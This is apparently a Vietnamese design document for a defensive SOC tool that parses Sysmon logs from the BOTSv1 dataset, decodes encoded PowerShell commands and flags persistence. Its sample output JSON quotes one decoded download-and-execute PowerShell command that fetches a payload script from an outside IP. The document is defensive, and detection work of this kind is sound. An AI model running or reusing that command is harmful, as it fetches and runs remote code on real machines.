# Thiết Kế Chi Tiết Skill 03: Thu Thập Log Máy Chủ (`log-collector`)
*(Skill Design Document: log-collector)*

- **Đường dẫn mã nguồn:** [`skills/log-collector/collect_logs.py`](file:///c:/Users/mcbao/Desktop/soc-agent/skills/log-collector/collect_logs.py)
- **Tài liệu hướng dẫn:** [`skills/log-collector/SKILL.md`](file:///c:/Users/mcbao/Desktop/soc-agent/skills/log-collector/SKILL.md)
- **Quy mô:** 236 dòng code (LOC)
- **Giai đoạn trong đồ thị:** Phase 2a (Nhánh rẽ song song Fan-out: Điều tra máy chủ nạn nhân)

---

## 🎯 1. Mục Đích & Trách Nhiệm Kỹ Thuật

Skill `log-collector` chịu trách nhiệm phân tích bằng chứng số trên máy chủ nạn nhân (`victim_ip`), tập trung vào sự kiện Windows Sysmon:
1. Thu thập và giải mã toàn bộ tiến trình khả nghi được khởi chạy trong cửa sổ thời gian sự cố ($\pm \text{window}$ phút).
2. Phát hiện hành vi duy trì truy cập (Persistence) thông qua Registry (`CurrentVersion\Run`) hoặc WMI Event Subscriptions.
3. Bóc tách dấu vết tạo tệp mã độc (File Droppers - Sysmon EventID 11) và kết nối mạng máy chủ (Sysmon EventID 3).
4. **Giải mã thông minh (Smart PowerShell Decoding)**: Tự động phát hiện và giải mã câu lệnh PowerShell Base64 EncodedCommand thành chuỗi lệnh dạng rõ.

---

## ⚙️ 2. Các Thuật Toán Cốt Lõi

### 2.1. Chiến Lược Lọc Thô Bằng Dòng Lệnh Grep-First (`get_filtered_lines`)
Thay vì nạp toàn bộ file log nặng hàng trăm MB vào bộ nhớ Python, hàm `get_filtered_lines()` sử dụng tiện ích dòng lệnh của hệ điều hành để tiền lọc:
- **Trên Windows (`os.name == 'nt'`)**:
  - Chia danh sách từ khóa tìm kiếm (`SEARCH_KWS`) thành từng nhóm 15 từ (`chunk_size = 15`).
  - Gọi lệnh: `findstr /I /C:"kw1" /C:"kw2" ... normalized_path`.
  - Đọc stream đầu ra `proc.stdout` bằng generator (`yield line`).
- **Trên Linux/macOS**:
  - Gom từ khóa bằng regex pattern: `kw1|kw2|kw3`.
  - Gọi lệnh: `grep -i -E "pattern" file_path`.

### 2.2. Thuật Toán Giải Mã Lệnh PowerShell Bị Mã Hóa (`decode_powershell`)
Kẻ tấn công thường sử dụng cờ `-EncodedCommand` (hoặc viết tắt `-enc`, `-e`, `-ec`) để giấu lệnh. Hàm thực hiện:
1. Dùng Regex phát hiện flag:
   ```regex
   -(?:enc|encodedcommand|e|ec)\s+([A-Za-z0-9+/=]+)
   ```
2. Lấy chuỗi Base64 `b64_str = match.group(1)`.
3. Giải mã nhị phân: `decoded_bytes = base64.b64decode(b64_str)`.
4. **Giải mã ký tự UTF-16LE**: Do kiến trúc nội bộ của PowerShell trên Windows biên dịch chuỗi bằng UTF-16LE, hàm gọi `decoded_bytes.decode('utf-16-le')`.

### 2.3. Bóc Tách Trường XML Sự Kiện Sysmon (`_raw` Regex Parsing)
Trong log Splunk BOTSv1, nội dung chi tiết của Sysmon nằm trong thẻ XML lồng trong trường `_raw`:
- Trích xuất EventID: `<EventID>(.*?)</EventID>`.
- Trích xuất EventData: Vòng lặp quét danh sách 17 trường phổ biến (`UtcTime`, `Image`, `CommandLine`, `User`, `SourceIp`, `DestinationIp`, `Hashes`, `TargetFilename`, `ParentImage`...):
  ```python
  f_match = re.search(f"<Data Name='{field}'>(.*?)</Data>", raw_norm)
  if f_match: data[field] = f_match.group(1)
  ```

### 2.4. Phân Loại Sự Kiện Theo Sysmon Event ID

```mermaid
flowchart TD
    RawEvent["Sự kiện Sysmon (Trong cửa sổ thời gian)"] --> CheckEID{EventID ?}
    
    CheckEID -->|EID 1| ProcCreate["Tạo tiến trình (Process Create)<br/>- Kiểm tra SUSPICIOUS_KEYWORDS<br/>- Giải mã PowerShell<br/>- Thu thập Hashes"]
    CheckEID -->|EID 3| NetConn["Kết nối mạng máy chủ (Network Connect)<br/>- destination_ip, destination_port<br/>- Gom cụm unique_external_ips"]
    CheckEID -->|EID 11| FileCreate["Tạo tệp trên đĩa (File Create)<br/>- target_filename, user<br/>- Bằng chứng File Dropper"]
    CheckEID -->|EID 12, 13, 14| RegPersist["Registry Persistence<br/>- CurrentVersion\\Run<br/>- AppInit_DLLs"]
    CheckEID -->|EID 19, 20, 21| WmiPersist["WMI Persistence<br/>- ActiveScriptEventConsumer<br/>- CommandLineEventConsumer"]
```

---

## 🔌 3. Giao Diện Dòng Lệnh (CLI Interface)

```bash
python3 skills/log-collector/collect_logs.py \
  --dest-ip "192.168.250.70" \
  --target-timestamp "2016-08-24T11:15:17.014122-0600" \
  --window 30 \
  --input-file "./data/sysmon_logs_botsv1.json" \
  --output-file "./reports/log_collector_result.json"
```

---

## 📦 4. Hợp Đồng Dữ Liệu Đầu Ra (`log_collector_result.json`)

```json
{
  "victim_ip": "192.168.250.70",
  "time_window": "2016-08-24 16:45:17+00:00 to 2016-08-24 17:45:17+00:00",
  "event_id_counter": {
    "1": 8,
    "3": 14,
    "11": 2
  },
  "suspicious_processes": [
    {
      "time": "2016-08-24T17:15:20.123Z",
      "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      "command_line": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...",
      "user": "CORP\\Administrator",
      "parent_image": "C:\\Windows\\System32\\cmd.exe",
      "decoded_command": "IEX (New-Object Net.WebClient).DownloadString('http://40.80.148.42/payload.ps1')",
      "hashes": {
        "MD5": "2A5F8E9C7D4B3A1F0E8C7D6B5A4F3E2D",
        "SHA256": "E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855"
      }
    }
  ],
  "unique_external_ips": ["40.80.148.42"],
  "all_hashes": ["2A5F8E9C7D4B3A1F0E8C7D6B5A4F3E2D"],
  "risk_level": "high"
}
```

---

## ⚠️ 5. Các Điểm Hạn Chế Cần Nâng Cấp Khi Sang Chuẩn Wazuh
1. **Lỗi `JSONDecodeError` khi đọc JSON Array**: Do cơ chế `findstr` lọc từng dòng, khi đọc file JSON có thụt lề (`indent=2`) của Wazuh, hàm sẽ nhận các dòng lẻ và sập.
2. **Không đọc được đối tượng lồng của Wazuh**: Wazuh Indexer lưu sẵn trong `data.win.eventdata.*` (ví dụ `data.win.eventdata.commandLine`). `collect_logs.py` tìm trường `_raw` không thấy nên bỏ qua toàn bộ.
3. **Hoàn toàn không có logic đọc Linux**: Chưa thể phân tích tệp `linux_auth_standard.json` để bóc tách các nỗ lực tấn công SSH brute-force (Rule ID 5710).
